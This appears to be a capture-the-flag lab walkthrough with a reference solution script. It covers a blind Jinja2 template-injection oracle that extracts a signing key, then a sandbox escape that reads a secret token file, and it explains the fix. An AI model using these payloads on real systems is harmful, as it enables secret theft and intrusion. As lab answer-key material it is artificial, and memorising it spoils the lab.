# Walkthrough: Signed exports (REST-INS-02)

**Engines:** Jinja2 3.1.6 sandbox, then a plain Jinja2 `Environment`, on Python 3.12 (worker `api-ins-exports`) ·
**Account:** `leo.martins` (analyst) · **API:** REST v2, `http://127.0.0.1:8580/api/v2`

| Step | Where | What | Technique |
|---|---|---|---|
| 1 | REST | `GET /api/v2/exports` announces an undocumented operation in a `Link` header | feature |
| 2 | REST | that operation checks file name patterns in Jinja2's sandbox and answers only 200 or 422: the export signing key, one bit at a time | blind |
| 3 | page | **Reports → Export templates** accepts a template signed with that key | feature |
| 4 | REST | signed templates render outside the sandbox | advanced |

## 1. A header, not a document (REST)

Sign in as `leo.martins` and copy the key from **My account → API access**. The export API is in the v2 document;
its response says a little more than its body:

```bash
export KEY=<your key from /account>
curl -s -i http://127.0.0.1:8580/api/v2/exports -H "X-API-Key: $KEY" | grep -E '^HTTP|^Link'
# HTTP/1.1 200 OK
# Link: </api/v2/exports/patterns:validate>; rel="https://api.nexaflow.example/rels/validate-pattern"
curl -s http://127.0.0.1:8580/api/v2/exports -H "X-API-Key: $KEY" | jq -c '.settings'
# {"delimiter":",","file_name_pattern":"{{ report.slug }}-{{ period }}.{{ exports.format }}","format":"csv","signed":true,"signing_key":"********","timezone":"Europe/London"}
curl -s http://127.0.0.1:8580/api/v2/exports/templates -H "X-API-Key: $KEY"
# {"templates":[{"id":"et_0c5a71e2","name":"Invoice register (standard CSV)","signed":true,"uploaded_at":"2026-11-02T08:00:00Z","uploaded_by":"NexaFlow export service"}]}
```

File names are patterns in the template language with `report`, `period` and `exports` (the export settings, which
include a signing key). Templates can be signed.

## 2. A pattern oracle (REST, blind)

```bash
curl -s http://127.0.0.1:8580/api/v2/exports/patterns:validate -H "X-API-Key: $KEY" -H "Content-Type: application/json" \
  -d '{"pattern":"{{ report.slug }}-{{ period }}.{{ exports.format }}"}'
# {"valid":true}
curl -s http://127.0.0.1:8580/api/v2/exports/patterns:validate -H "X-API-Key: $KEY" -H "Content-Type: application/json" \
  -d '{"pattern":"{{ report.name }}.csv"}'
# {"error":{"code":"invalid_pattern","message":"The pattern does not produce a valid file name."}}
```

The rendered name never comes back: 200 when it is a valid file name, 422 when it is not (or does not render). A
pattern that renders a slash only when a condition fails is a one-bit question:

```bash
p() { curl -s -o /dev/null -w "%{http_code}\n" http://127.0.0.1:8580/api/v2/exports/patterns:validate -H "X-API-Key: $KEY" \
        -H "Content-Type: application/json" -d "$(jq -n --arg p "$1" '{pattern:$p}')"; }
p "export{% if ''.__class__ %}{% else %}/{% endif %}.csv"                                          # 422: sandboxed
p "export{% if exports.signing_key %}{% else %}/{% endif %}.csv"                                   # 200
p "export{% if exports.signing_key is string and exports.signing_key|length == 20 %}{% else %}/{% endif %}.csv"   # 200
p "export{% if exports.signing_key >= '8' %}{% else %}/{% endif %}.csv"                            # 422
```

The pattern renders in a sandbox (`__class__` is refused), but the settings object it is given holds the key, and a
comparison is allowed. The key is 20 hexadecimal characters; `key >= prefix + c` holds exactly when the next
character is `c` or later, so a binary search finds each character in four checks: 80 requests for the key, plus one
to confirm it with `==`.

## 3. A signed upload (page)

**Reports → Export templates** (`/reports/export-templates`) uploads a template with a name, a body and an optional
signature: *HMAC-SHA256 of the body with the workspace's export signing key, as the export service publishes it*.
Unsigned templates render in restricted mode:

```
Upload: name "Ageing summary (unsigned)", body {{ cycler.__init__.__globals__.__builtins__.open('/srv/worker/secrets/node-token').read() }}, no signature
→ “Ageing summary (unsigned)” uploaded as et_ab68fc39 (unsigned).
```

```bash
curl -s http://127.0.0.1:8580/api/v2/exports/et_ab68fc39/render -H "X-API-Key: $KEY" -H "Content-Type: application/json" -d '{"report":1}'
# {"error":{"code":"render_failed","message":"The export template could not be rendered: SecurityError."}}
```

Sign the same body with the extracted key:

```bash
BODY="{{ cycler.__init__.__globals__.__builtins__.open('/srv/worker/secrets/node-token').read() }}"
printf '%s' "$BODY" | openssl dgst -sha256 -hmac 3d7e016f80fdd83e7248 | sed 's/^.* //'
# fb6ad611b32a68a790843cb91af6865544c099d2d68df8b9e1818cda0fad0829
```

```
Upload: name "Ageing summary", the same body, signature fb6ad611…0829
→ “Ageing summary” uploaded as et_f345e4ed (signed).
```

A wrong signature is refused: *The signature does not match this template. Upload it unsigned, or with the
signature published with it.*

## 4. A trusted render (REST, advanced)

```bash
curl -s http://127.0.0.1:8580/api/v2/exports/et_f345e4ed/render -H "X-API-Key: $KEY" -H "Content-Type: application/json" -d '{"report":1}'
```

```json
{"content":"20d1dd64ada3fc1222636018579c74f8","name":"Ageing summary","signed":true,"template":"et_f345e4ed"}
```

The content is the 32-hex node token of the export service, and the lab page reports *The rendering node's private
token was read and returned by export.render*.

## 5. Why it works

Two injection points in one service:

- `vulnerable_pattern_check()` renders the pattern in a `SandboxedEnvironment`, but with `ExportSettings`, whose
  `signing_key` is the key. A sandbox limits what a template can call, not what it can read and compare; 200 or 422
  is enough to read it.
- `vulnerable_render()` gives signed templates a plain `jinja2.Environment()`, where `cycler.__init__.__globals__`
  leads to Python's builtins.

The signature was meant to say *published by the export service*; it became a permission to leave the sandbox, held
by anyone who learns the key.

## 6. The fix

On the patched build every question about the key answers 422, while ordinary patterns still pass:

```bash
p "export{% if exports.signing_key is string %}{% else %}/{% endif %}.csv"     # 422
p "{{ report.slug }}-{{ period }}.{{ exports.format }}"                         # 200
```

`secure_pattern_check()` renders in an `ImmutableSandboxedEnvironment` with the export format only, and
`secure_render()` renders every template, signed or not, in that sandbox with plain data. Uploads and signatures
work as before; a correctly signed template with the payload above fails to render (`SecurityError`).

## 7. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580
```

```
[0] signed in as leo.martins; API key nfk_548f…
[1] GET /api/v2/exports  Link: </api/v2/exports/patterns:validate>; rel="https://api.nexaflow.example/rels/validate-pattern"
    settings: {'delimiter': ',', 'file_name_pattern': '{{ report.slug }}-{{ period }}.{{ exports.format }}', 'format': 'csv', 'signed': True, 'signing_key': '********', 'timezone': 'Europe/London'}
[2] the default pattern: 200; with a space: 422
    exports.signing_key is a string of 20 characters
    export signing key 89968cfd8f9a4b14e0fa (80 checks, confirmed with ==)
[3] uploaded 'Ageing summary (unsigned)' as et_3d1150a9 (unsigned)
    rendering it unsigned: 422 {"error":{"code":"render_failed","message":"The export template could not be rendered: SecurityError."}}
[3] uploaded 'Ageing summary' as et_fac9dd34 (signed)
[4] POST /api/v2/exports/et_fac9dd34/render: signed=True, content 6c86c311dabada369e04b229587dd9cf
OBJECTIVE: node token of api-ins-exports: 6c86c311dabada369e04b229587dd9cf
```

It takes a few seconds. On the patched build it stops with `BLOCKED at step 2: the pattern context holds no signing
key (every check answers 422)` and exits with status 1; with a key taken from the vulnerable build, it stops at
step 4.

The full script (`solution.py`, Python 3 standard library only):

```python
#!/usr/bin/env python3
"""REST-INS-02 Signed exports: a pattern oracle to a trusted template. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
  1. REST   GET /api/v2/exports announces POST /api/v2/exports/patterns:validate in its Link header      (feature)
  2. REST   patterns:validate renders a file name pattern in Jinja2's sandbox with the export settings,
            which hold the export signing key; the only answer is 200 (valid file name) or 422: a binary
            search over the key's 20 hex characters                                                  (blind)
  3. page   Reports -> Export templates: upload a template signed with HMAC-SHA256(key, body)        (feature)
  4. REST   POST /api/v2/exports/{id}/render: signed templates render in a plain Jinja2 Environment,
            so the template reaches Python's builtins and reads the node token                       (advanced)
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 2, and at step 4 when the signing key is already known).
"""
from __future__ import annotations

import argparse
import hashlib
import hmac
import html
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

TOKEN_FILE = "/srv/worker/secrets/node-token"
HEX = "0123456789abcdef"
KEY_LENGTH = 20
# A valid file name when the condition holds, "export/.csv" (not a file name) when it does not.
ORACLE = "export{%% if %s %%}{%% else %%}/{%% endif %%}.csv"
READ_TOKEN = "{{ cycler.__init__.__globals__.__builtins__.open('%s').read() }}" % TOKEN_FILE


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        return json.loads(self.text) if self.text else None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.app = app.rstrip("/")
        self.browser = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.browser.open(self.app + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict, csrf_from: str | None = None) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(csrf_from or path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.browser.open(self.app + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def api(self, method: str, path: str, body=None, headers: dict | None = None,
            content_type: str = "application/json") -> Response:
        hdrs = {"X-API-Key": self.key, **(headers or {})}
        data = None
        if body is not None:
            data = body.encode() if isinstance(body, str) else json.dumps(body).encode()
            hdrs["Content-Type"] = content_type
        req = urllib.request.Request(self.app + path, data=data, method=method, headers=hdrs)
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def step1_validate_route(nf: NexaFlow) -> str:
    r = nf.api("GET", "/api/v2/exports")
    link = re.search(r"<([^>]+)>", r.headers.get("Link") or "")
    if r.status != 200 or not link:
        raise Blocked(f"step 1: no Link header on GET /api/v2/exports ({r.status})")
    print(f"[1] GET /api/v2/exports  Link: {r.headers['Link']}")
    print(f"    settings: {r.json()['settings']}")
    return link.group(1)


def valid(nf: NexaFlow, route: str, pattern: str) -> bool:
    r = nf.api("POST", route, {"pattern": pattern})
    if r.status not in (200, 422):
        raise Blocked(f"step 2: unexpected answer {r.status}: {r.text[:200]}")
    return r.status == 200


def step2_signing_key(nf: NexaFlow, route: str) -> str:
    default = valid(nf, route, "{{ report.slug }}-{{ period }}.{{ exports.format }}")
    print(f"[2] the default pattern: {'200' if default else '422'}; with a space: "
          f"{'200' if valid(nf, route, '{{ report.name }}.csv') else '422'}")
    if not valid(nf, route, ORACLE % f"exports.signing_key is string and exports.signing_key|length == {KEY_LENGTH}"):
        raise Blocked("step 2: the pattern context holds no signing key (every check answers 422)")
    print(f"    exports.signing_key is a string of {KEY_LENGTH} characters")
    key, checks = "", 0
    for _ in range(KEY_LENGTH):              # the largest c with key >= prefix + c is the next character
        low, high = 0, len(HEX) - 1
        while low < high:
            mid = (low + high + 1) // 2
            checks += 1
            if valid(nf, route, ORACLE % f"exports.signing_key >= '{key + HEX[mid]}'"):
                low = mid
            else:
                high = mid - 1
        key += HEX[low]
    if not valid(nf, route, ORACLE % f"exports.signing_key == '{key}'"):
        raise Blocked(f"step 2: the extracted key {key} does not match")
    print(f"    export signing key {key} ({checks} checks, confirmed with ==)")
    return key


def upload(nf: NexaFlow, name: str, body: str, signature: str) -> str:
    """Reports -> Export templates -> Upload; returns the new template's id from the confirmation."""
    status, page = nf.post_form("/reports/export-templates", {"name": name, "body": body, "signature": signature})
    match = re.search(r"uploaded as (et_[0-9a-f]{8}) \((signed|unsigned)\)", html.unescape(page))
    if not match:
        error = re.search(r'<div class="flash flash-error"[^>]*>(.*?)</div>', page, re.S)
        raise Blocked(f"step 3: the upload was refused ({status}: {html.unescape(error.group(1)) if error else ''})")
    print(f"[3] uploaded {name!r} as {match.group(1)} ({match.group(2)})")
    return match.group(1)


def step3_signed_template(nf: NexaFlow, key: str) -> str:
    signature = hmac.new(key.encode(), READ_TOKEN.encode(), hashlib.sha256).hexdigest()
    return upload(nf, "Ageing summary", READ_TOKEN, signature)


def render(nf: NexaFlow, template_id: str) -> Response:
    return nf.api("POST", f"/api/v2/exports/{template_id}/render", {"report": 1})


def step4_node_token(nf: NexaFlow, template_id: str) -> str:
    r = render(nf, template_id)
    content = (r.json() or {}).get("content", "") if r.status == 200 else ""
    match = re.fullmatch(r"\s*([0-9a-f]{32})\s*", content)
    if not match:
        raise Blocked(f"step 4: the signed template did not read the file ({r.status}: {r.text[:200]})")
    print(f"[4] POST /api/v2/exports/{template_id}/render: signed={r.json()['signed']}, content {content.strip()}")
    return match.group(1)


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    route = step1_validate_route(nf)
    key = step2_signing_key(nf, route)
    unsigned = upload(nf, "Ageing summary (unsigned)", READ_TOKEN, "")
    r = render(nf, unsigned)
    print(f"    rendering it unsigned: {r.status} {r.text.strip()[:160]}")
    template_id = step3_signed_template(nf, key)
    return step4_node_token(nf, template_id)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="leo.martins")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: node token of api-ins-exports: {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
